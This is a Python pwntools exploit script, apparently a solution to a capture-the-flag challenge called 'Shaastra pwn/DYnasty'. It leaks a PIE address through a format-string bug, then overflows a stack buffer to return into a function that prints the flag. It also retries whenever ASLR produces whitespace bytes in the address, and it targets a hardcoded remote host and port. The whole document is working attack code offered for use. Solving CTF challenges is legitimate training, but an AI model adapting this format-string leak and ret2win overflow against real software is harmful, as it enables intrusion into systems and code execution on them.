#!/usr/bin/env python3
# Shaastra pwn/DYnasty -- format-string PIE leak + ret2win (pf) stack overflow
from pwn import *
import re, sys, time
context.arch = 'amd64'

HOST, PORT       = "34.100.195.217", 5000
OFF_PF           = 0x1169         # pf() -> system("cat D_A_flag.txt")
OFF_RETMAIN      = 0x120c         # return-into-main, leaked by %15$p -> PIE base
OFF_RET          = 0x101a         # bare `ret`, fixes 16-byte alignment for system()
PAD              = 72             # 0x40 buffer + 8 saved rbp
WS               = set(b"\x09\x0a\x0b\x0c\x0d\x20")   # scanf("%s") stops on these


def attempt(factory):
    io = factory()
    try:
        # stage 1: format string leaks base+0x120c
        io.recvuntil(b"Enter input: ", timeout=10)
        io.sendline(b"%15$p")
        leak = int(io.recvline(timeout=10).strip(), 16)
        base = leak - OFF_RETMAIN
        if base & 0xfff:
            io.close(); return None
        # stage 2: unbounded 2nd scanf -> overwrite RA; ret gadget realigns
        payload = b"A" * PAD + p64(base + OFF_RET) + p64(base + OFF_PF)[:6]
        if WS & set(payload[PAD:]):
            io.close(); return "RETRY"        # addr byte is whitespace -> new ASLR
        io.recvuntil(b"Enter input again: ", timeout=10)
        io.sendline(payload)
        out = io.recvrepeat(2); io.close(); return out
    except Exception:
        try:
            io.close()
        except Exception:
            pass
        return None


def main():
    if len(sys.argv) > 1 and sys.argv[1] != "remote":
        factory = lambda: process([sys.argv[1]], stdin=PTY, stdout=PTY)   # local test
    else:
        factory = lambda: remote(HOST, PORT, timeout=10)
    for i in range(50):
        r = attempt(factory)
        if r in (None, "RETRY"):
            time.sleep(0.3); continue
        txt = r.decode(errors="replace")
        m = re.search(r"Shaastra\{[^}]*\}", txt)
        if m:
            print(m.group(0)); return
    print("exhausted attempts")


if __name__ == "__main__":
    main()
